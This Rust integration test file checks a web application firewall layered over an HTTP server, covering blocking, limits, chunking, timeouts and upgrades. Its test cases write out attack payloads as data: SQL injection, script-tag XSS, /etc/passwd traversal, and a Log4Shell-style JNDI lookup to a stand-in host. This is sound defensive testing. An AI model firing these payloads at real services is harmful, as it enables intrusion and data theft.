// Copyright (c) 2026 Gembit Soultan Shirazi <gembit.soultan@gmail.com>. All rights reserved.

//! What the firewall does with requests, over real connections, for services that
//! take the whole body at once and for those that stream.

#![allow(
    missing_docs,
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::indexing_slicing
)]

mod common;

use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use common::{Server, request};
use gwaf::schema::{Operation, Schema};
use gwaf::{Confidence, FailMode, Phase, Rule, Severity, TargetKind, Waf, op};
use gwaf_http::Firewall;
use kinetio_http::stream::{BodyReader, ResponseWriter};
use kinetio_http::{HeaderList, Request, Response, Service, ServiceExt, StatusCode};

/// Answers with the body it got, and counts its calls.
struct Echo {
    streamed: bool,
    calls: Arc<AtomicUsize>,
}

impl Service for Echo {
    async fn call(&self, req: Request<'_>) -> Response {
        self.calls.fetch_add(1, Ordering::Relaxed);
        Response::new(StatusCode::OK).body(req.body().to_vec())
    }

    fn is_stream(&self, _: &Request<'_>) -> bool {
        self.streamed
    }

    async fn call_stream(&self, _: Request<'_>, mut body: BodyReader, mut out: ResponseWriter) {
        self.calls.fetch_add(1, Ordering::Relaxed);
        out.send_head(StatusCode::OK, HeaderList::new());
        let mut piece = Vec::new();
        while let Ok(1..) = body.read(&mut piece).await {
            if out.write(&piece).await.is_err() {
                return;
            }
            piece.clear();
        }
        out.finish(None);
    }
}

/// An echo behind a firewall, once as each kind of service.
fn echoes(
    waf: &Waf,
    layer: impl Fn(Firewall) -> Firewall + Send + Clone + 'static,
) -> [(Server, Arc<AtomicUsize>); 2] {
    [false, true].map(|streamed| {
        let calls = Arc::new(AtomicUsize::new(0));
        let (waf, layer, counted) = (waf.clone(), layer.clone(), calls.clone());
        let server = Server::start(move || {
            let echo = Echo {
                streamed,
                calls: counted,
            };
            echo.layer(layer(Firewall::new(&waf)))
        });
        (server, calls)
    })
}

fn waf() -> Waf {
    Waf::builder().build().unwrap()
}

const JSON: &[(&str, &str)] = &[("Content-Type", "application/json")];
const FORM: &[(&str, &str)] = &[("Content-Type", "application/x-www-form-urlencoded")];

#[test]
fn attacks_do_not_reach_the_service() {
    for (server, calls) in echoes(&waf(), |f| f) {
        for (target, headers, body) in [
            ("/search?id=1%27+OR+1%3D1--", &[][..], ""),
            ("/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E", &[], ""),
            ("/files?p=..%2f..%2fetc%2fpasswd", &[], ""),
            (
                "/api",
                JSON,
                r#"{"q":"1 UNION SELECT password FROM users"}"#,
            ),
            ("/api", FORM, "c=%3Cscript%3Ealert(1)%3C%2Fscript%3E"),
            // A neighbour that is malformed must not hide an attack.
            ("/?%zz=1&id=1%27+OR+1%3D1--", &[], ""),
            ("/?id=1%27+OR+1%3D1--&broken=%", &[], ""),
            ("/?=1%27+OR+1%3D1--", &[], ""),
            ("/", &[("Host", "evil.com/../../etc/passwd")], ""),
            ("/", &[("User-Agent", "${jndi:ldap://evil.example/a}")], ""),
        ] {
            let method = if body.is_empty() { "GET" } else { "POST" };
            let reply = server.send(method, target, headers, body.as_bytes());
            assert_eq!(reply.status, 403, "{target} {body}");
            // Which rule it was is for the log. A client that is told works
            // around it.
            assert_eq!(reply.text(), "Forbidden\n");
        }
        assert_eq!(calls.load(Ordering::Relaxed), 0);
    }
}

#[test]
fn ordinary_traffic_passes_unchanged() {
    for (server, calls) in echoes(&waf(), |f| f) {
        let cases = [
            ("/api/v1/orders/12345", &[][..], ""),
            ("/search?q=golang+web+framework", &[], ""),
            ("/api", JSON, r#"{"name":"Alice","qty":3}"#),
            ("/api", FORM, "email=user%40example.com&msg=Thanks"),
            ("/api", JSON, r#"{"c":"use the <b>bold</b> tag"}"#),
        ];
        for (target, headers, body) in cases {
            let method = if body.is_empty() { "GET" } else { "POST" };
            let reply = server.send(method, target, headers, body.as_bytes());
            assert_eq!((reply.status, reply.text().as_str()), (200, body));
        }
        assert_eq!(calls.load(Ordering::Relaxed), cases.len());
    }
}

/// Where a request may go on uninspected, a service that got only the part the
/// firewall reads would store half a file.
#[test]
fn bodies_arrive_whole_whatever_their_size() {
    let limits = gwaf::Limits {
        body: 100_000,
        ..gwaf::Limits::default()
    };
    let waf = Waf::builder()
        .limits(limits)
        .fail_mode(FailMode::Open)
        .build()
        .unwrap();
    for (server, _) in echoes(&waf, |f| f) {
        for size in [1, 65_536, 99_999, 100_000, 100_001, 100_002, 3 << 20] {
            let body: Vec<u8> = (0..size).map(|i| b'a' + (i % 23) as u8).collect();
            let headers = [("Content-Type", "application/octet-stream")];
            // Both sides are busy at once, as the echo does not wait.
            let mut client = server.connect();
            let mut sender = client.stream.try_clone().unwrap();
            let message = request("POST", "/", &headers, &body);
            let sending = std::thread::spawn(move || {
                std::io::Write::write_all(&mut sender, &message).unwrap();
            });
            let reply = client.reply(false);
            sending.join().unwrap();
            assert_eq!(reply.status, 200, "{size}");
            assert!(reply.body == body, "{size}: got {}", reply.body.len());
        }
    }
}

#[test]
fn a_body_over_the_limit_is_refused_before_it_has_arrived() {
    let (server, calls) = echoes(&waf(), |f| f).into_iter().nth(1).unwrap();
    let mut client = server.connect();
    client.send(b"POST / HTTP/1.1\r\nHost: a\r\nContent-Length: 1000000000\r\n\r\n");
    client.send(&vec![b'A'; (1 << 20) + 1]);
    assert_eq!(client.head().status, 403);
    assert_eq!(calls.load(Ordering::Relaxed), 0);
}

#[test]
fn a_chunked_attack_is_seen_whole() {
    for (server, calls) in echoes(&waf(), |f| f) {
        let mut client = server.connect();
        client.send(b"POST / HTTP/1.1\r\nHost: a\r\nContent-Type: application/json\r\nTransfer-Encoding: chunked\r\n\r\n");
        for piece in [
            r#"{"q":"1 UNI"#,
            r#"ON SELECT pass"#,
            r#"word FROM users"}"#,
        ] {
            client.send(format!("{:x}\r\n{piece}\r\n", piece.len()).as_bytes());
            std::thread::sleep(Duration::from_millis(5));
        }
        client.send(b"0\r\n\r\n");
        assert_eq!(client.reply(false).status, 403);
        assert_eq!(calls.load(Ordering::Relaxed), 0);
    }
}

#[test]
fn the_block_response_is_the_callers() {
    let custom = |f: Firewall| {
        f.on_block(|req, decision| {
            let rule = decision.finding().unwrap().rule().id.to_string();
            Response::text(req.path().to_owned())
                .status(StatusCode::from_u16(418).unwrap())
                .header("x-rule", rule)
        })
    };
    for (server, _) in echoes(&waf(), custom) {
        let reply = server.get("/a?id=1%27+OR+1%3D1--");
        assert_eq!((reply.status, reply.text().as_str()), (418, "/a"));
        assert!(reply.header("x-rule").unwrap().parse::<u32>().unwrap() > 0);
    }
}

#[test]
fn every_request_is_reported_once() {
    for inspect in [false, true] {
        let seen = Arc::new(Mutex::new(Vec::new()));
        let log = seen.clone();
        let layer = move |f: Firewall| {
            let log = log.clone();
            let f = f.on_decision(move |req, decision| {
                let line = (req.path().to_owned(), decision.is_blocked());
                log.lock().unwrap().push(line);
            });
            if inspect {
                f.inspect_responses(1000)
            } else {
                f
            }
        };
        for (server, _) in echoes(&waf(), layer) {
            server.get("/ok");
            server.get("/bad?id=1%27+OR+1%3D1--");
            server.send("POST", "/bad", JSON, br#"{"q":"1 UNION SELECT a FROM b"}"#);
            server.send("POST", "/ok", JSON, b"{}");
            let want = [
                ("/ok", false),
                ("/bad", true),
                ("/bad", true),
                ("/ok", false),
            ];
            let got = std::mem::take(&mut *seen.lock().unwrap());
            assert_eq!(got, want.map(|(path, blocked)| (path.to_owned(), blocked)));
        }
    }
}

/// A rule that reads the address proves that the address was given.
#[test]
fn the_address_of_the_client_is_known() {
    let mut rule = Rule::new(
        900_001,
        Phase::RequestHeaders,
        TargetKind::RemoteAddr,
        op::equals(*b"127.0.0.1"),
    );
    rule.severity = Severity::Critical;
    rule.confidence = Confidence::Certain;
    let waf = Waf::builder().rules([rule]).build().unwrap();
    for (server, _) in echoes(&waf, |f| f) {
        assert_eq!(server.get("/").status, 403);
    }
}

/// A browser asks before it sends, and gRPC has headers of its own. Neither is an
/// argument, and blocking one looks like a CORS fault to whoever searches for it.
#[test]
fn preflights_and_grpc_framing_pass() {
    for (server, _) in echoes(&waf(), |f| f) {
        let cases: [(&str, &[(&str, &str)]); 5] = [
            (
                "OPTIONS",
                &[
                    ("Origin", "https://app.example.com"),
                    ("Access-Control-Request-Method", "POST"),
                    (
                        "Access-Control-Request-Headers",
                        "content-type,authorization",
                    ),
                ],
            ),
            (
                "OPTIONS",
                &[
                    ("Origin", "https://evil.tld"),
                    ("Access-Control-Request-Method", "DELETE"),
                    ("Access-Control-Request-Headers", "x-grpc-web,grpc-timeout"),
                ],
            ),
            (
                "POST",
                &[
                    ("Content-Type", "application/grpc"),
                    ("TE", "trailers"),
                    ("grpc-timeout", "10S"),
                ],
            ),
            (
                "POST",
                &[
                    ("Content-Type", "application/grpc-web+proto"),
                    ("x-grpc-web", "1"),
                ],
            ),
            ("OPTIONS", &[]),
        ];
        for (method, headers) in cases {
            let reply = server.send(method, "/pkg.Svc/Method", headers, b"");
            assert_eq!(reply.status, 200, "{method} {headers:?}");
        }
    }
}

#[test]
fn undeclared_routes_are_reported_and_a_closed_schema_refuses_them() {
    let schema = |closed| {
        let schema = Schema::new(vec![Operation {
            method: "POST".into(),
            path: "/api/orders".into(),
            ..Operation::default()
        }])
        .unwrap();
        if closed { schema.closed() } else { schema }
    };
    for closed in [false, true] {
        let waf = Waf::builder().schema(schema(closed)).build().unwrap();
        let seen = Arc::new(AtomicUsize::new(0));
        let count = seen.clone();
        let layer = move |f: Firewall| {
            let count = count.clone();
            f.on_undeclared_route(move |req| {
                assert_eq!(req.path(), "/shadow");
                count.fetch_add(1, Ordering::Relaxed);
            })
        };
        for (server, _) in echoes(&waf, layer) {
            assert_eq!(server.send("POST", "/api/orders", &[], b"").status, 200);
            let status = server.get("/shadow").status;
            assert_eq!(status == 200, !closed, "{status}");
            // Seen although it is refused for something else.
            assert_eq!(server.get("/shadow?id=1%27+OR+1%3D1--").status, 403);
        }
        assert_eq!(seen.load(Ordering::Relaxed), 4);
    }
}

/// A client that never ends its request holds memory and a connection.
#[test]
fn a_slow_body_gets_a_408() {
    let quick = |f: Firewall| f.body_timeout(Duration::from_millis(100));
    let (server, calls) = echoes(&waf(), quick).into_iter().nth(1).unwrap();
    let mut client = server.connect();
    client.send(b"POST / HTTP/1.1\r\nHost: a\r\nContent-Length: 10\r\n\r\nabc");
    let start = Instant::now();
    assert_eq!(client.head().status, 408);
    assert!(start.elapsed() < Duration::from_secs(5));
    assert_eq!(calls.load(Ordering::Relaxed), 0);
}

/// On a live route the service answers each piece before the next is sent, which
/// would never happen if the firewall waited for the end.
#[test]
fn a_live_route_talks_both_ways() {
    for inspect in [false, true] {
        let live = move |f: Firewall| {
            let f = f.live(|req| req.path() == "/talk");
            if inspect {
                f.inspect_responses(1000)
            } else {
                f
            }
        };
        let (server, _) = echoes(&waf(), live).into_iter().nth(1).unwrap();
        let mut client = server.connect();
        client.send(b"POST /talk HTTP/1.1\r\nHost: a\r\nTransfer-Encoding: chunked\r\n\r\n");
        assert_eq!(client.head().status, 200);
        for word in ["one", "two", "three"] {
            client.send(format!("{:x}\r\n{word}\r\n", word.len()).as_bytes());
            assert_eq!(client.chunk().unwrap().unwrap(), word.as_bytes());
        }
        client.send(b"0\r\n\r\n");
        assert_eq!(client.chunk().unwrap(), Err(String::new()));
        // The head is inspected all the same.
        assert_eq!(server.get("/talk?id=1%27+OR+1%3D1--").status, 403);
    }
}

/// kinetio-http hands on what follows a request with an `Upgrade` header, so a
/// body that is not declared would reach the service without being inspected.
#[test]
fn bytes_after_an_upgrade_request_are_not_a_body() {
    let (server, _) = echoes(&waf(), |f| f).into_iter().nth(1).unwrap();
    for protocol in ["websocket", "h2c", "x"] {
        let mut client = server.connect();
        client.send(
            format!(
                "POST / HTTP/1.1\r\nHost: a\r\nConnection: upgrade\r\nUpgrade: {protocol}\r\n\r\n"
            )
            .as_bytes(),
        );
        client.send(b"1 UNION SELECT password FROM users");
        client.stream.shutdown(std::net::Shutdown::Write).unwrap();
        let reply = client.reply(false);
        assert_eq!(
            (reply.status, reply.text().as_str()),
            (200, ""),
            "{protocol}"
        );
    }
    // With a length it is a body like any other.
    let body = br#"{"q":"1 UNION SELECT password FROM users"}"#;
    let headers = [
        ("Upgrade", "websocket"),
        ("Content-Type", "application/json"),
    ];
    assert_eq!(server.send("POST", "/", &headers, body).status, 403);
}

/// The firewall reads ahead of the service. Past its limit it must not read
/// further than the service does, or one upload would fill the memory.
#[test]
fn a_service_that_does_not_read_holds_the_client_back() {
    struct Idle;
    impl Service for Idle {
        async fn call(&self, _: Request<'_>) -> Response {
            Response::new(StatusCode::OK)
        }
        fn is_stream(&self, _: &Request<'_>) -> bool {
            true
        }
        async fn call_stream(&self, _: Request<'_>, _body: BodyReader, out: ResponseWriter) {
            kinetio_http::time::sleep(Duration::from_secs(2)).await;
            out.finish(None);
        }
    }
    let waf = Waf::builder().fail_mode(FailMode::Open).build().unwrap();
    let server = Server::start(move || Idle.layer(Firewall::new(&waf)));
    let mut client = server.connect();
    client.send(b"POST / HTTP/1.1\r\nHost: a\r\nContent-Length: 1000000000\r\n\r\n");
    let wait = Some(Duration::from_millis(200));
    client.stream.set_write_timeout(wait).unwrap();
    let piece = vec![b'a'; 1 << 20];
    let mut sent = 0;
    while let Ok(n) = std::io::Write::write(&mut client.stream, &piece) {
        sent += n;
        // What fits in the buffers of two sockets is far less.
        assert!(sent < 64 << 20, "the whole upload was read into memory");
    }
    assert!(sent > 1 << 20);
}
